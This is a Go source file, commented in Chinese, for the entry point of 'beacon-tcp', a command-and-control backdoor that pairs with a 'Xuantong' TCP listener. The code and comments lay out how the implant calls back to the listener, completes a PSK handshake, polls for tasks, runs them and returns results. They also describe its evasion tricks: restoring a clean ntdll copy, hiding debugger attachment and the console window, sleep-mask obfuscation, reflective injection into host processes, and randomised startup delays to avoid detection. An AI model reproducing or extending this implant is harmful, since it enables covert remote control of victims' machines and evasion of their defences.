// Command beacon-tcp 是玄同 TCP 监听器（spec=tcp/v1）的配套后门。
//
// 它与监听器成对工作：连上 XTLP/1 数据面 → 完成 PSK 握手 → 循环 POLL 领任务
// → 执行 → RESULT 回写。控制通道只认 XTLP/1，只持有 1 个 PSK；所有任务内容由
// master 拼好、监听器原样中转，本程序按任务类型解释执行。
//
// # 为什么锁 go 1.20
//
// Win7 只支持到 Go 1.20（Go 1.21+ 要求 Win10/Server2016）。因此本模块声明
// go 1.20、只用标准库，并且不引用 xuantong/sdk（后者声明 go 1.27，go 1.20 无法
// 编译它）——线上格式共用 xuantong/tcpproto（同为 go 1.20 的纯标准库模块）。
//
// # 用法
//
//	beacon-tcp -init                 # 生成 beacon.json（内含 PSK，0600）
//	beacon-tcp                       # 读 beacon.json 并回连
//	beacon-tcp -listener 10.0.0.5:27901 -psk <64位hex>   # 命令行覆盖
package main

import (
	"context"
	"flag"
	"fmt"
	"log"
	"os"
	"os/signal"
	"syscall"
	"time"
)

// 运行时护栏。
const (
	// minBackoff / maxBackoff 是断线重连的退避区间。
	minBackoff = 3 * time.Second
	maxBackoff = 30 * time.Second
	// dialTimeout 是建连超时。
	dialTimeout = 10 * time.Second
	// pollIntervalFloor 是轮询间隔下限：避免 sleep=0 把监听器和本机都打满。
	pollIntervalFloor = 1 * time.Second
	// handshakeTimeout 是握手阶段的读写超时。
	handshakeTimeout = 15 * time.Second
)

func main() {
	// 无黑窗：默认构建是 GUI 子系统（-H=windowsgui），这里为空转；只有控制台
	// 调试版才会命中并脱离控制台。放在最早期，避免窗口闪一下。
	hideConsoleWindow()

	// 进程级隐蔽初始化尽量早做：恢复 ntdll 干净副本、隐藏调试器附加、安静化
	// 控制台。失败只降级（见 stealthStart），不影响后门功能。
	stealthStart()

	// 子进程模式（PE 插件隔离执行）必须在装载配置之前分流：子进程只做事，
	// 不连监听器、不读密钥文件。
	childKind := flag.String("run-plugin", "", "内部使用：以子进程方式执行插件（pe）")
	childEntry := flag.String("run-plugin-entry", "go", "内部使用：子进程执行的插件入口")
	configPath := flag.String("c", "./beacon.json", "配置文件路径")
	flag.StringVar(configPath, "config", "./beacon.json", "配置文件路径（-c 的别名）")
	listener := flag.String("listener", "", "覆盖监听器地址（host:port）")
	pskHex := flag.String("psk", "", "覆盖 PSK（64 位 hex）")
	sleep := flag.Int("sleep", 0, "覆盖心跳间隔（秒）")
	initOnly := flag.Bool("init", false, "只生成/补齐配置文件后退出")
	once := flag.Bool("once", false, "领一条任务执行完就退出（自测用）")
	maskTest := flag.Bool("mask-test", false, "内部测试：反复执行睡眠混淆并打印自检标记")
	// 注入/克隆载荷（编译期已注入配置）会被反射加载进宿主进程内执行：此时
	// 进程的命令行属于宿主（例如 cmd.exe /c ping ...），绝不能把它交给
	// flag.Parse——遇到未知参数时 flag 包会直接 os.Exit(2)，把宿主进程带走。
	// 这类载荷不需要命令行参数（配置全部编译期注入），跳过解析即可。
	if embeddedConfigValue == "" {
		flag.Parse()
		if *childKind != "" {
			runPluginChild(*childKind, *childEntry)
			return
		}
		if *maskTest {
			runSleepMaskSelfTest()
			return
		}
	}

	cfg, created, err := loadConfig(*configPath, override{listener: *listener, psk: *pskHex, sleep: *sleep})
	if err != nil {
		log.Fatalf("装载配置失败：%v", err)
	}
	if created {
		log.Printf("已生成配置：%s（权限 0600，内含 PSK）", *configPath)
	}
	if *initOnly {
		fmt.Fprintf(os.Stderr, "配置已就绪：%s\n监听器地址：%s\n", *configPath, cfg.ListenerAddr)
		return
	}
	b, err := newBeacon(cfg)
	if err != nil {
		log.Fatalf("初始化失败：%v", err)
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	log.Printf("后门启动：beacon_id=%s，主机=%s，监听器=%s，sleep=%ds",
		b.host.BeaconID, b.host.Hostname, cfg.ListenerAddr, b.sleepSeconds())
	// 首次回连前随机等待：打散「进程刚启动就外联」的行为特征。
	startupDelay(cfg.StartupDelaySeconds)
	if err := b.runLoop(ctx, *once); err != nil {
		log.Printf("退出：%v", err)
	}
}
